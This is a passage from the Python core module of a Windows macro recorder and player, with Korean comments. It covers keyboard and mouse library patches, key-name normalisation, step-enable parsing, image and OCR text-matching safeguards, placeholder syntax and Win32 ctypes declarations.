            key = key[len(side):]
    return {"control": "ctrl", "win": "windows", "escape": "esc"}.get(key, key)


_COMBO_KEYS = frozenset({"ctrl", "shift", "alt", "windows"})
_NO_REPEAT_KEYS = _COMBO_KEYS | {"alt gr", "caps lock", "num lock", "scroll lock", "ime hangul mode", "hanja", "ime kanji mode"}


def _name_media_keys():
    """음량·재생 같은 특수 키(가상 키 0xA6~0xB7)에 제 이름을 준다(2026-12-25).

    keyboard 라이브러리는 키 번호로 Windows에 이름을 묻는데, 이 키들은 번호가 글자 키와 같고 앞에 E0만 더 붙는다
    (음량 올림 = E0 30, B = 30). 그래서 음량 올림이 'B'로 녹화됐고, 거꾸로 대문자 'B'를 재생하면 음량 키가 나갔다.
    음소거=D, 음량 내림=C, 다음 곡=P, 이전 곡=Q, 재생=G, 정지=J, 홈페이지=M, 계산기=F도 같다. 이름표를 만드는 한 곳에서
    고쳐 녹화·키 캡처·재생·단축키가 모두 같은 이름을 쓴다."""
    try:
        import keyboard._winkeyboard as winkb
        original, official = winkb.get_event_names, winkb.official_virtual_keys
    except Exception:
        return
    if getattr(original, "names_media_keys", False):
        return

    def get_event_names(scan_code, vk, is_extended, modifiers):
        if 0xA6 <= vk <= 0xB7 and vk in official:
            return iter((official[vk][0],))
        return original(scan_code, vk, is_extended, modifiers)

    get_event_names.names_media_keys = True
    with winkb.tables_lock:
        winkb.get_event_names = get_event_names
        for table in (winkb.to_name, winkb.from_name, winkb.scan_code_to_vk):
            table.clear()               # 이미 만든 이름표가 있으면 다음에 쓸 때 새로 만든다


_name_media_keys()


# 진짜 키보드가 '확장 키'(E0) 표시를 붙여 보내는 키: Page Up~↓, Insert·Delete, Windows·메뉴, 숫자판 /, Num Lock,
# 오른쪽 Ctrl·Alt, 음량·재생 키. 이 표시가 없으면 번호로 읽는 프로그램(게임 등)에는 ←가 숫자판 4로, 음량 올림이 B로 보인다.
_EXTENDED_KEYS = frozenset({*range(0x21, 0x29), 0x2D, 0x2E, 0x5B, 0x5C, 0x5D, 0x6F, 0x90, 0xA3, 0xA5, *range(0xA6, 0xB8)})
_NUMPAD_OPERATORS = {"*": 0x6A, "+": 0x6B, "-": 0x6D, "/": 0x6F}


def _send_keys_like_a_keyboard():
    """keyboard 라이브러리가 키를 내보내는 자리를 진짜 키보드와 같게 한다(2026-12-26 실제 입력 시험).

    - 확장 키 표시를 붙인다.
    - '- / + *'는 이름이 같은 숫자판 키가 먼저 골라져, 글자판의 '-'가 숫자판 '-'로 나갔다. 글자판을 먼저 고른다."""
    try:
        import keyboard._winkeyboard as winkb
        send, setup = winkb._send_event, winkb._setup_name_tables
    except Exception:
        return
    if getattr(send, "like_a_keyboard", False):
        return

    def send_event(code, event_type):
        vk = -code if code < 0 else winkb.scan_code_to_vk.get(code, 0)
        return send(code, event_type | 1 if vk in _EXTENDED_KEYS else event_type)

    def setup_name_tables():
        setup()
        for name, numpad in _NUMPAD_OPERATORS.items():
            entries = winkb.from_name.get(name)
            if entries and entries[0][1][1] == numpad:
                entries.sort(key=lambda item: item[1][1] == numpad)

    send_event.like_a_keyboard = True
    winkb._send_event, winkb._setup_name_tables = send_event, setup_name_tables


_send_keys_like_a_keyboard()


def replay_key_code(key):
    """재생이 누를 키. '+'와 '*'는 글자판에서 Shift를 눌러야 나온다 - Shift 없이 적혀 있으면 숫자판에서 친 것이다."""
    if key in ("+", "*") and not window_utils.shift_is_down():
        try:
            import keyboard._winkeyboard as winkb
            for code in keyboard.key_to_scan_codes(key):
                if winkb.scan_code_to_vk.get(code) == _NUMPAD_OPERATORS[key]:
                    return code
        except Exception:
            pass
    return key


def _keep_mouse_points():
    """마우스 단추·휠 신호에 **그 순간의 자리**(point)를 담는다(2026-12-26 실제 입력 시험).

    mouse 라이브러리는 자리를 알면서도 버린다. 그래서 신호를 나중에 처리하는 스레드에서 그때의 커서 자리를 읽었고, 처리가
    밀리면(첫 클릭 그림을 찍는 0.2초) 이미 옮겨 간 자리가 적혔다: 한 곳을 누르고 다음 곳으로 간 클릭이 두 곳을 잇는
    '끌기'로 녹화됐다. 신호를 만드는 순간은 Windows가 훅을 부른 그때라 커서가 아직 누른 자리에 있다."""
    try:
        import mouse._winmouse as winmouse
        from mouse._mouse_event import ButtonEvent, WheelEvent
    except Exception:
        return
    if getattr(winmouse.ButtonEvent, "keeps_point", False):
        return

    def keeping(kind):
        class Kept(kind):
            keeps_point = True

            def __new__(cls, *args):
                event = super().__new__(cls, *args)
                try:
                    event.point = winmouse.get_position()
                except Exception:
                    event.point = None
                return event
        Kept.__name__ = kind.__name__
        return Kept

    winmouse.ButtonEvent, winmouse.WheelEvent = keeping(ButtonEvent), keeping(WheelEvent)


_keep_mouse_points()


def mouse_event_point(event, mouse):
    """이 신호가 일어난 자리. 자리가 없는 신호면 지금 커서 자리."""
    return getattr(event, "point", None) or mouse.get_position()


def normalize_key_name(name):
    """키 이름 하나를 매크로가 누를 수 있는 이름으로. 모르는 이름은 손대지 않는다."""
    if not isinstance(name, str) or not name:
        return name
    if name == " ":
        return "space"
    key = name.strip()
    return _BROWSER_KEY_NAMES.get(key.lower(), key)


_RECORDED_CONTROL_NAMES = {
    "ctrl": "left ctrl", "control": "left ctrl",
    "left control": "left ctrl", "right control": "right ctrl",
}


def _recorded_key_identity(name):
    normalized = str(normalize_key_name(name) or "").lower()
    return _RECORDED_CONTROL_NAMES.get(normalized, normalized)


def _recorded_step_time(step):
    """녹화한 입력의 시각에서 Pause로 멈춰 있던 시간을 뺀 것. timestamp는 장면 사진을 찾는 열쇠라 따로 둔다."""
    return step.get("at", step["timestamp"])


def _release_open_holds(steps, pending, keys):
    """녹화 도중 끊긴 키(keys)를 정리한다. 누른 채 다른 입력을 했으면 그 자리에서 뗀 것으로 적고(지우면 Ctrl+C의 'c'만
    글자로 남는다), 아무것도 안 했으면 누름을 지운다. pending: 아직 안 뗀 키 → steps의 자리들(_pending_key_downs)."""
    own = {i for key in keys for i in pending[key]}
    for key in [k for k in reversed(list(pending)) if k in keys]:
        first = pending[key][0]
        if any(i > first and i not in own and step["type"] not in ("move", "key_up") for i, step in enumerate(steps)):
            start = steps[first]
            start["type"] = "key_down"
            steps.append({
                "type": "key_up", "key": start["key"], "x": start["x"], "y": start["y"],
                "duration_ms": 0, "path": None, "timestamp": time.time(),
            })
            del pending[key]
    removed = {i for key in keys for i in pending.pop(key, ())}
    if removed:
        order = [i for i in range(len(steps)) if i not in removed]
        steps[:] = [steps[i] for i in order]
        moved = {old: new for new, old in enumerate(order)}
        for key, indices in pending.items():
            pending[key] = [moved[i] for i in indices]


def types_as_character(key):
    """키보드 액션의 키가 '누를 키'가 아니라 '칠 글자'인가 - 기호·한글·전각처럼 Shift나 자판 배치에 따라 자리가 다른 글자.

    keyboard 라이브러리는 이름을 키로 바꿀 때 Shift를 버린다: '@'는 '2' 키, '!'는 '1' 키로 나갔고 일본 자판에선
    '='가 '-'로 나갔다(4차 점검 다른 나라 Windows). 영문자·숫자는 키로 누른다 - 게임 단축키처럼 키 자체가 필요한 곳이 있다."""
    return (isinstance(key, str) and len(key) == 1 and key.isprintable() and not key.isspace()
            and not (key.isascii() and key.isalnum()))


def step_is_enabled(step):
    """이 사이클 스텝을 실행하는가.

    **없는 필드 = 활성**이다 - 이 문법을 모르는 옛 저장 파일이 그대로 돌아야 한다.
    문제는 `is False`로만 보면 `"enabled": "false"`나 `0`처럼 **글자·숫자로 적힌 거짓**을
    못 알아본다는 것이다. 화면은 늘 불리언을 쓰지만 손으로 고친 .json과 AI가 쓴 매크로는
    그렇지 않고, 그러면 **꺼둔 줄 아는 스텝이 그대로 돈다**(실측). 결제 확인을 누르는
    스텝이라면 이 방향의 실수가 훨씬 비싸다.

    이 판단은 최소 다섯 군데가 똑같이 해야 한다 - 실행 본문, 시작 지점 변환표, 녹화 분할
    두 곳, 그리고 AI 런타임의 "실행할 것이 있는가". 한 곳에만 두는 이유가 그것이다
    (같은 계산을 두 벌로 두면 언젠가 어긋난다)."""
    if not isinstance(step, dict) or "enabled" not in step:
        return True
    value = step.get("enabled")
    if value is None:
        return True              # 명시적 null은 "의견 없음"으로 본다
    if isinstance(value, str):
        return value.strip().casefold() not in ("false", "0", "no", "off", "")
    return bool(value)


# 저장 파일 형식 버전. 이 필드가 없는 파일은 0세대(도입 이전에 저장된 것)로 본다.
#
# 지금까지의 마이그레이션은 전부 "이 필드가 있나 없나"로 세대를 추측해왔다 - global_cycle_order
# → global_cycles → global_sequence, action_ids → actions 같은 것들. 필드가 늘어날수록 그
# 추측은 애매해지는데, 최근에도 enabled·repeat_interval_* 등이 새로 붙었다. 앞으로는 이 숫자
# 하나로 "이 파일은 몇 세대인가"를 구조적으로 알 수 있다.
#
# 올릴 때: 예전 파일을 그대로 읽으면 틀리게 해석되는 변경을 했을 때만 올린다. 필드를 새로
# 더하기만 한 경우는(없으면 기본값으로 읽히므로) 올릴 필요가 없다.
SCHEMA_VERSION = 1
# 저장 칸 개정 번호. SCHEMA_VERSION(읽는 방식이 바뀔 때)과 달리 **칸을 더하기만 해도** 올린다 - 형식 번호가 그대로라
# 새 앱이 저장한 파일을 옛 앱이 열면 경고가 없었고, 다시 저장하면 새 설정(예: 📌 고정한 판단)이 말없이 사라졌다.
# 아는 칸 목록(script_known_fields)이 바뀌면 tests/test_format_revision.py가 이 번호를 올리라고 알려 준다.
FORMAT_REVISION = 2


# Dry-run (rehearsal) mode: caps how many simulated action steps a single dry run can log before
# auto-stopping, so an infinite/duration-based loop can't flood the UI log (there's no real wait
# time to naturally throttle it, unlike a real run).
DRY_RUN_MAX_STEPS = 300
DRY_RUN_STEP_DELAY = 0.15

# "매번 조금씩 다르게 움직이기"가 클릭 좌표를 흔드는 반경(px). **설정 화면에
# 적은 약속과 같은 숫자여야 한다** - 그곳은 "상하좌우 3px 이내"라고 말하고
# 있고, 사용자는 그 숫자를 보고 "작은 아이콘에도 괜찮겠지"를 판단한다.
# 예전에는 좌/우/휠 클릭만 혼자 5를 써서, 가장 많이 쓰는 액션이 약속보다 격하게
# 빗나갔다(실측 확인). 한 곳에 모으고 시험으로 묶어 다시 어긋나지 않게 한다.
CLICK_JITTER_PX = 3

# 조건 이미지가 "무늬가 없다"고 볼 기준(회색조 표준편차). 실측으로 정한 값이다.
#
# **완전 단색 템플릿은 화면 어디에나 1.0000점으로 맞는다.** 무작위 잡음에서도 그렇다 -
# 쓰는 비교 방식(TM_CCOEFF_NORMED)이 평균을 빼고 표준편차로 나누는데, 단색이면 그
# 나누는 값이 0이라 계산이 무너지기 때문이다. 그러면 "이 버튼이 보이면 눌러라"가
# **언제나 참**이 되고, 화면 인식 클릭은 엉뚱한 자리를 누른다. 사용자는 조건이 일하고 있다고
# 믿는데 실은 아무것도 안 거르고 있다.
#
# 경계가 절벽이라 잡기 쉽다: 픽셀 하나만 1 달라도 점수가 0.037로 떨어진다(표준편차 0.02).
# 반대로 평범한 UI 조각은 표준편차가 40을 넘는다. 그래서 0에 아주 가까울 때만 막으면
# 멀쩡한 이미지를 거절할 일이 없다.
FLAT_TEMPLATE_STD = 0.01


def template_gray(image_b64):
    """올린 이미지(base64)를 화면과 견줄 흑백 배열로. 색 수를 줄인 PNG·흑백 PNG·GIF는 먼저 RGB로 바꾼다 - 그대로
    cvtColor에 넣으면 예외가 나서, 대기 트리거는 매크로를 정지하고 백그라운드 감시는 그 아래를 확인하지 못했다."""
    with Image.open(io.BytesIO(base64.b64decode(image_b64))) as source:
        return cv2.cvtColor(np.array(source.convert("RGB")), cv2.COLOR_RGB2GRAY)


def _dst_gap_seconds(naive_dt):
    """이 PC 시간대에서 naive_dt가 **없는 시각**(봄 서머타임으로 건너뛴 구간)이면 건너뛴 길이(초), 아니면 0.
    없는 시각은 타임스탬프로 바꿨다가 되돌리면 다른 시각(보통 1시간 뒤)이 된다. 한국·일본엔 서머타임이 없어 늘 0."""
    try:
        back = datetime.fromtimestamp(naive_dt.timestamp())
    except (OverflowError, OSError, ValueError, AttributeError):
        return 0
    diff = (back.replace(tzinfo=None) - naive_dt.replace(tzinfo=None)).total_seconds()
    return diff if diff > 0 else 0


TEXT_MATCH_MODES = ("contains", "word")


def _compact_with_word_starts(spaced_text):
    """OCR 글자(띄어쓰기 있음) → (공백 없는 글자, 각 글자가 낱말의 시작인가). 비교는 공백을 지운 쪽에서 한다
    (OCR이 띄어쓰기를 자주 틀리므로) - 대신 어디가 낱말의 시작이었는지는 원래 글에서 기억해 둔다."""
    compact, starts = [], []
    gap = True
    for ch in str(spaced_text or ""):
        if ch.isspace():
            gap = True
            continue
        prev_is_word = bool(compact) and compact[-1].isalnum()
        starts.append(gap or not prev_is_word or not ch.isalnum())
        compact.append(ch)
        gap = False
    return "".join(compact), starts


def text_appears(target, spaced_text, mode="contains"):
    """찾을 말(target: 소문자·공백 없음)이 화면 글자에 있나.

    - contains(옛 기본): 어디든 들어 있으면 참 - "완료"가 "미완료"에도, "확인"이 "미확인"에도 걸린다.
    - word(새 조건의 기본, 4차 점검 A3): **낱말의 시작**에서 시작해야 참 - "완료되었습니다"·"작업 완료"는 맞고
      "미완료"·"incomplete"는 아니다. 뒤에 붙는 말(되었습니다·건)은 그대로 허용한다(한국어는 낱말 뒤에 말이 붙는다).
      띄어 쓰지 않은 "작업완료"도 안 맞는다 - 그럴 때는 '포함'을 고른다."""
    if not target:
        return False
    compact, starts = _compact_with_word_starts(spaced_text)
    if mode != "word":
        return target in compact
    i = compact.find(target)
    while i != -1:
        if starts[i]:
            return True
        i = compact.find(target, i + 1)
    return False


def normalized_search_texts(raw_texts, on_blank=None):
    """글자 조건이 찾을 말들을 견주기 좋은 모양으로. **비어버리는 것은 걸러낸다.**

    양쪽 다 소문자로 바꾸고 공백을 지운다 - OCR이 띄어쓰기를 자주 틀리기 때문이다.
    그런데 **공백만 적힌 말**은 지우고 나면 빈 텍스트가 되고, 빈 텍스트는 어떤 글자 안에도
    들어 있다. 그러면 "이 글자가 보이면 눌러라"가 **언제나 참**이 되어 화면과 무관하게
    발동한다 - 무늬 없는 이미지가 화면 아무 데나 맞던 것과 같은 모양이다.

    어떻게 들어오나: 글자 칸에 공백을 하나 눌렀거나, 낱말을 지우면서 뒤 공백이 남았거나,
    AI가 쓴 매크로에 " "가 들어간 경우. 전부 눈에 안 보이는 실수다.

    on_blank(원래글자)가 있으면 걸러낸 것마다 불러준다 - 부르는 쪽이 사용자에게 알린다.
    """
    쓸것 = []
    for raw in raw_texts or []:
        if not raw:
            continue
        고른것 = str(raw).lower().replace(" ", "")
        if not 고른것.strip():
            if on_blank:
                on_blank(raw)
            continue
        쓸것.append(고른것)
    return 쓸것

# 조건이 맞았을(또는 끝내 안 맞았을) 때 무엇을 할지 - 그 닫힌 목록.
#
# **여기가 그 목록의 단일 진실 공급원이다.** _apply_trigger_directive의 분기와 반드시
# 같아야 하고, script_format와 backend/server도 각자 베껴 두고 있다(시험이 셋을 맞춰본다).
#
# "skip"은 not_detected_action 전용이다 - "못 찾았으면 그냥 넘어가라"는 뜻이라
# after_trigger 쪽에는 나오지 않는다.
TRIGGER_DIRECTIVES = ("resume", "stop", "restart", "stop_after_action", "stop_after_cycle",
                      "break_cycle", "variable_edit", "change_order", "sequence")
TRIGGER_DIRECTIVES_WITH_SKIP = TRIGGER_DIRECTIVES + ("skip",)

# 조건의 종류 - 이것도 닫힌 목록이다(_evaluate_single_condition의 갈래와 같아야 한다).
CONDITION_TYPES = ("image", "text", "variable", "signal", "time")

# 신호 조건이 기다릴 수 있는 상태. "any"는 성공이든 실패든 오기만 하면 된다는 뜻이다.
# 첫 번째가 기본값이다(모르는 값을 만나면 이쪽으로 물러난다).
SIGNAL_EXPECT = ("ok", "error", "any")


def template_has_no_pattern(template):
    """회색조 템플릿에 무늬가 없는가(=어디에나 맞아버리는가). 판단 불가면 False."""
    try:
        return float(template.std()) < FLAT_TEMPLATE_STD
    except Exception:
        return False


def action_display_name(action, 기본="액션"):
    """안내문에서 액션을 부를 이름. **id보다 name이 먼저다.**

    안쪽 코드가 액션을 가리킬 때는 id(UUID)가 옳다 - 이름은 겹칠 수 있으니까. 그런데
    그 값이 그대로 사용자 안내에 들어가면 "'713a9019-67e9-...'의 반복 횟수가 잘못되어
    한 번만 실행합니다"가 된다. UUID는 화면 어디에도 안 나오므로 사용자는 **어느
    액션인지 알 길이 없고**, 고치러 갈 곳도 못 찾는다.

    중복 방지 키(once_key)는 계속 id를 써야 한다 - 이름이 같은 액션 둘이 한 번의 안내로
    합쳐지면 안 되기 때문이다. 그래서 '가리키는 이름'과 '보여줄 이름'을 나눈다."""
    return action.get("name") or action.get("id") or action.get("type") or 기본


def bad_value_note(value, 최대=60):
    """안내 끝에 붙일 "무엇이 잘못됐는지". 값을 보여주되 통째로 쏟지는 않는다.

    타입 이름만 보여주면 **범위가 틀린 경우를 설명하지 못한다.** 녹화 재생 배속 0은
    엄연한 정수라 "invalid int"가 되는데, 그 말을 본 사용자는 타입이 틀린 줄 알고
    엉뚱한 곳을 고치러 간다. 실제로는 "0은 배속이 될 수 없다"가 하고 싶었던 말이다.

    반대로 목록·사전을 그대로 찍으면 상태줄이 데이터로 덮인다. 그래서 짧은 값은 값
    그대로, 덩어리는 종류와 크기로 말한다.

    이 저장소의 다른 안내 스무 곳은 이미 값을 보여주고 있었다 - 이 함수는 뒤처진
    몇 곳을 거기에 맞추면서, 덩어리를 쏟지 않는 부분만 더한 것이다.

    **여기서는 무슨 일이 있어도 예외가 나가면 안 된다.** 이 함수가 불리는 자리는
    이미 "설정이 잘못됐다"를 알리는 중이라, 여기서 터지면 **곱게 물러나던 실패가
    매크로를 죽이는 실패로 바뀐다.** 그게 공허한 걱정이 아닌 이유: 파이썬은 자릿수가
    4300을 넘는 정수를 str()로 바꾸려 하면 ValueError를 낸다(3.11부터). 저장 파일이나
    AI가 쓴 매크로에 그런 숫자가 들어올 수 있고, 실제로 기존 시험이 이 경로를 밟는다.
    타입 이름만 쓰던 예전 코드가 이 문제를 피해 갔던 것이므로, 값을 보여주려면 그
    안전함을 잃지 않아야 한다."""
    try:
        if isinstance(value, (list, tuple, dict, set)):
            return "%s %d개" % (type(value).__name__, len(value))
        글 = str(value)
        return 글 if len(글) <= 최대 else 글[:최대] + "..."
    except Exception:
        # str()도 len()도 실패할 수 있다(자릿수 큰 정수, __str__가 터지는 객체 등).
        # 그때는 예전처럼 종류만 말한다 - 덜 친절해도 안내는 나간다.
        try:
            return type(value).__name__
        except Exception:
            return "알 수 없는 값"

# 창 닫기 요청을 보낸 뒤 "정말 닫혔는지" 지켜보는 시간. 짧게 잡는다 - 저장 여부를
# 묻고 있으면 어차피 사람이 답할 때까지 안 닫히므로, 더 기다려봐야 매크로만 느려진다.
CLOSE_WINDOW_CONFIRM_SECONDS = 1.5

# 실행 시점에 값으로 바뀌는 자리표시자. `${변수}`와 `${비밀:이름}`이 **같은 모양**인 것은
# 의도된 것이다(backend/credentials.py 주석 참고) - 사용자가 문법을 하나만 배우면 된다.
# 여기서 둘을 함께 처리하는 이유는 _expand_placeholders 주석에 적어 두었다.
PLACEHOLDER_RE = re.compile(r"\$\{([^{}]{1,200})\}")
# `${}`(빈 이름)는 **`$` 글자 하나**다. 명령·파일 내용에 `${HOME}` 같은 글이 그대로 있어야 할 때 `${}{HOME}`으로 적는다.
# 빈 이름은 변수·입력·비밀을 찾는 모든 검사가 지나치는 모양이라 "없는 변수"로 잘못 걸리지 않는다.
_FILL_RE = re.compile(r"\$\{([^{}]{0,200})\}")
LITERAL_DOLLAR = "${}"
SECRET_PREFIX = "비밀:"

class _TimerBoost:
    """Windows 타이머 1ms 요청을 켰다 껐다 한다(timeBeginPeriod/timeEndPeriod는 짝이 맞아야 한다)."""
    FINE_DELAY = 0.1        # 시간 조건이 10초 안으로 다가오면 다음 확인 간격이 0.1초 이하가 된다(_next_poll_delay)

    def __init__(self):
        self.raised = False

    def want(self, fine):
        if bool(fine) == self.raised:
            return
        try:
            if fine:
                ctypes.windll.winmm.timeBeginPeriod(1)
            else:
                ctypes.windll.winmm.timeEndPeriod(1)
            self.raised = bool(fine)
        except Exception:
            pass


class _LazyModule:
    """첫 사용 때 불러오는 모듈 껍데기(4차 점검 G6). pyautogui는 pyscreeze·mouseinfo(tkinter)·pyrect(doctest·pdb)까지
    끌고 와 앱을 켤 때 CPU를 크게 썼다. 읽기·쓰기를 진짜 모듈로 넘기므로 `pyautogui.PAUSE = 0`·시험의 바꿔 끼우기도 그대로 된다."""

    def __init__(self, name, setup=None):
        object.__setattr__(self, "_lazy_name", name)
        object.__setattr__(self, "_lazy_setup", setup)
        object.__setattr__(self, "_lazy_module", None)

    def _load(self):
        module = object.__getattribute__(self, "_lazy_module")
        if module is None:
            import importlib
            module = importlib.import_module(object.__getattribute__(self, "_lazy_name"))
            object.__setattr__(self, "_lazy_module", module)
            setup = object.__getattribute__(self, "_lazy_setup")
            if setup is not None:
                setup(module)
        return module

    def __getattr__(self, attr):
        return getattr(self._load(), attr)

    def __setattr__(self, attr, value):
        setattr(self._load(), attr, value)

    def __delattr__(self, attr):
        delattr(self._load(), attr)


def _tune_pyautogui(module):
    # Optimize PyAutoGUI performance for maximum speed and smoothness
    module.PAUSE = 0.0
    module.MINIMUM_DURATION = 0.0
    module.MINIMUM_SLEEP = 0.0


pyautogui = _LazyModule("pyautogui", _tune_pyautogui)

# NOTE on the ctypes signatures below (GetWindowLongW/SetWindowLongW/GetParent/MessageBeep/
# SetLayeredWindowAttributes): these look unused *within this file*, but they are NOT dead code.
# Setting .argtypes/.restype mutates the shared, process-wide `ctypes.windll.user32` function
# objects. backend/recording_overlay.py, backend/editor_overlay.py, and backend/server.py's
# preview_coords() all call GetParent/GetWindowLongW/SetWindowLongW WITHOUT declaring their own
# signatures - they rely on this module (imported first, via `from macro_core import MacroEngine`)
# having already configured 64-bit-safe types. Without this, ctypes' default int-sized restype
# would truncate HWND pointers on 64-bit Windows. Do not remove without adding equivalent
# signatures directly in those files first. See ROADMAP.md P1-2.
ctypes.windll.user32.GetWindowLongW.argtypes = [
    wintypes.HWND,
    ctypes.c_int
]
ctypes.windll.user32.GetWindowLongW.restype = ctypes.c_long

ctypes.windll.user32.SetWindowLongW.argtypes = [
    wintypes.HWND,
    ctypes.c_int,
    ctypes.c_long
]
ctypes.windll.user32.SetWindowLongW.restype = ctypes.c_long

ctypes.windll.user32.GetParent.argtypes = [
    wintypes.HWND
]
ctypes.windll.user32.GetParent.restype = wintypes.HWND

ctypes.windll.user32.MessageBeep.argtypes = [
    wintypes.UINT
]
ctypes.windll.user32.MessageBeep.restype = wintypes.BOOL

ctypes.windll.user32.SetLayeredWindowAttributes.argtypes = [
    wintypes.HWND,
    wintypes.DWORD,
    ctypes.c_byte,
    wintypes.DWORD
]
ctypes.windll.user32.SetLayeredWindowAttributes.restype = wintypes.BOOL

# Used by _precise_spin_wait (time-condition scheduling - see ROADMAP.md) to briefly bump the
# macro thread to TIME_CRITICAL priority during the final busy-wait spin right before a scheduled
# moment, then restore it - reduces the chance the OS preempts the thread mid-spin.
THREAD_PRIORITY_TIME_CRITICAL = 15
ctypes.windll.kernel32.GetCurrentThread.restype = wintypes.HANDLE
ctypes.windll.kernel32.GetThreadPriority.argtypes = [wintypes.HANDLE]
ctypes.windll.kernel32.GetThreadPriority.restype = ctypes.c_int
ctypes.windll.kernel32.SetThreadPriority.argtypes = [wintypes.HANDLE, ctypes.c_int]
ctypes.windll.kernel32.SetThreadPriority.restype = wintypes.BOOL


# ⌨️ 엔진이 보낸 키 기록 - Ornel의 전역 단축키(F7~F10·Pause·사용자가 정한 정지 키)가 **매크로가 보낸 키**에
# 스스로 반응하지 않게 한다. keyboard 라이브러리는 프로그램이 보낸 키도 단축키로 처리해서, ERP의 F10(메뉴) 단계가
# 매크로를 멈추고 일지엔 '사용자가 정지'로 남았다. 모든 엔진(사람 실행·AI 실행 사본)이 같이 쓴다.
_INJECTED_KEYS = {}
_INJECTED_KEYS_LOCK = threading.Lock()
INJECTED_HOTKEY_WINDOW = 0.6


def _hotkey_parts(combo):
    return [part.strip().lower() for part in str(combo or "").replace(" ", "").split("+") if part.strip()]


def note_injected_keys(combo):
    """엔진이 지금 이 키(조합)를 보낸다."""
    now = time.monotonic()
    with _INJECTED_KEYS_LOCK:
        for part in _hotkey_parts(combo):
            _INJECTED_KEYS[part] = now


def hotkey_injected_recently(combo, within=INJECTED_HOTKEY_WINDOW):
    """이 단축키를 이루는 키를 모두 엔진이 방금(within초 안에) 보냈는가 - 그렇다면 사람이 누른 것이 아니다."""
    parts = _hotkey_parts(combo)
    if not parts:
        return False
    now = time.monotonic()
    with _INJECTED_KEYS_LOCK:
        return all(now - _INJECTED_KEYS.get(part, -1e9) <= within for part in parts)


# '평범한 십진수'만 숫자로 견준다(4차 점검 다른 나라 Windows). float()은 '007'·'1e3'·'nan'·'1_000'·'７'까지 받아,
# '007' == '7', 17자리 주문번호 두 개가 같다고 나왔다(float은 15~16자리 넘어 뭉갠다).
_PLAIN_NUMBER_RE = re.compile(r"[+-]?(?:0|[1-9][0-9]*)(?:\.[0-9]+)?")
PLAIN_NUMBER_MAX_DIGITS = 15


def plain_number(text):
    """글자가 평범한 십진수(앞자리 0 없음, 지수·밑줄·nan 없음, 15자리 이하)면 float, 아니면 None. 전각 숫자는 바꿔 읽는다."""
    if not isinstance(text, str):
        return None
    cleaned = unicodedata.normalize("NFKC", text).strip()
    if not _PLAIN_NUMBER_RE.fullmatch(cleaned):
        return None
    if sum(ch.isdigit() for ch in cleaned) > PLAIN_NUMBER_MAX_DIGITS:
        return None
    return float(cleaned)


class MacroTriggerException(Exception):
    pass

class RestartException(MacroTriggerException):
    pass

class ChangeOrderException(MacroTriggerException):
    def __init__(self, new_order, loop_mode, loop_val):
        self.new_order = new_order
        self.loop_mode = loop_mode
        self.loop_val = loop_val

class CycleBreakException(MacroTriggerException):
    pass

def _tail_can_lead_to(acc, target):
    """지금까지 이어붙인 글자(acc)에 단어를 더 붙여서 target을 만들 수 있는가.

    acc의 **접미사** 중 하나가 target의 접두사여야만 가능하다. 예를 들어 target이
    "확인"일 때 acc가 "설정을"로 끝나면 뒤에 무엇을 붙여도 "확인"이 안 나오므로
    거기서 멈춘다. acc가 "확"으로 끝나면 다음 단어가 "인..."일 수 있으니 계속한다.
    (_find_all_matches의 텍스트 갈래에서 왜 이 확인이 필요한지 적어 두었다.)"""
    if not acc or not target:
        return False
    for length in range(min(len(acc), len(target) - 1), 0, -1):
        if target.startswith(acc[-length:]):
            return True
    return False


# 📥 화면 글자를 담을 때 줄을 어떻게 이을지(4차 점검 D2). joined = 예전처럼 한 줄(칸이 없는 옛 변수에 값 저장),
# lines = 줄마다 줄바꿈(새 변수에 값 저장의 기본 - 목록 반복에 바로 쓴다), table = 줄은 줄바꿈·칸은 탭.
OCR_LAYOUTS = ("joined", "lines", "table")


def ocr_layout_text(words, layout="lines"):
    """OCR 단어 상자 [(글자, x, y, w, h)]를 줄·칸에 맞춰 글자로. 줄 = 높이가 비슷한 단어들, 칸 = 글자 높이의
    1.5배 넘게 떨어진 곳. 붙어 있는 글자(일본어처럼 글자마다 상자)는 띄우지 않고 잇는다."""
    items = []
    for word in words or []:
        try:
            text, x, y, w, h = word
            x, y, w, h = float(x), float(y), float(w), float(h)
        except (TypeError, ValueError):
            continue
        if str(text).strip() and h > 0 and all(math.isfinite(v) for v in (x, y, w, h)):
            items.append((str(text), x, y, w, h))
    if not items:
        return ""
    heights = sorted(item[4] for item in items)
    unit = heights[len(heights) // 2]
    rows = []
    for item in sorted(items, key=lambda it: it[2] + it[4] / 2):
        center = item[2] + item[4] / 2
        if rows and abs(center - rows[-1]["center"]) <= unit * 0.6:
            row = rows[-1]
            row["words"].append(item)
            row["center"] = sum(w[2] + w[4] / 2 for w in row["words"]) / len(row["words"])
        else:
            rows.append({"center": center, "words": [item]})
    lines = []
    for row in rows:
        cells, current, prev = [], "", None
        for item in sorted(row["words"], key=lambda it: it[1]):
            if prev is None:
                current = item[0]
            else:
                gap = item[1] - (prev[1] + prev[3])
                if layout == "table" and gap > unit * 1.5:
                    cells.append(current)
                    current = item[0]
                else:
                    current += ("" if gap < unit * 0.15 else " ") + item[0]
            prev = item
        cells.append(current)
        lines.append("\t".join(cells))
    return "\n".join(lines)


def _ocr_words_are_adjacent(left_word, right_word):
    """OCR 단어 둘이 같은 줄에서 하나의 문구를 이룰 만큼 가까운가."""
    try:
        _, lx, ly, lw, lh = left_word
        _, rx, ry, _rw, rh = right_word
        lx, ly, lw, lh, rx, ry, rh = map(
            float, (lx, ly, lw, lh, rx, ry, rh))
    except (TypeError, ValueError, OverflowError):
        return False
    if not all(math.isfinite(value) for value in (lx, ly, lw, lh, rx, ry, rh)):
        return False
    if lw <= 0 or lh <= 0 or rh <= 0:
        return False
    line_height = max(lh, rh)
    same_line = abs((ly + lh / 2) - (ry + rh / 2)) <= line_height * 0.75
    horizontal_gap = rx - (lx + lw)
    return same_line and -line_height * 0.5 <= horizontal_gap <= line_height * 2.5


# 새 액션의 기본 이름. **엔진이 실행할 줄 아는 종류를 모두** 적는다 - 빠지면 내부 이름이 대문자로 그대로
# 이름이 되어(예: 'RUN_COMMAND 3') 목록·실행 기록·알림에 찍혔다(2026-11-07 실제 앱 확인, 12종이 빠져 있었다).
# 이름은 액션 목록이 보여 주는 종류 이름(main.js describeAction)과 같게 둔다. tests/test_names_not_touched.py가 맞댄다.
DEFAULT_ACTION_NAMES = {
    'single': '좌클릭', 'right': '우클릭', 'middle': '휠 클릭', 'multi': '다중 클릭', 'drag': '드래그',
    'scroll_up': '스크롤 위로', 'scroll_down': '스크롤 아래로', 'record': '화면 녹화', 'key_down': '키보드',
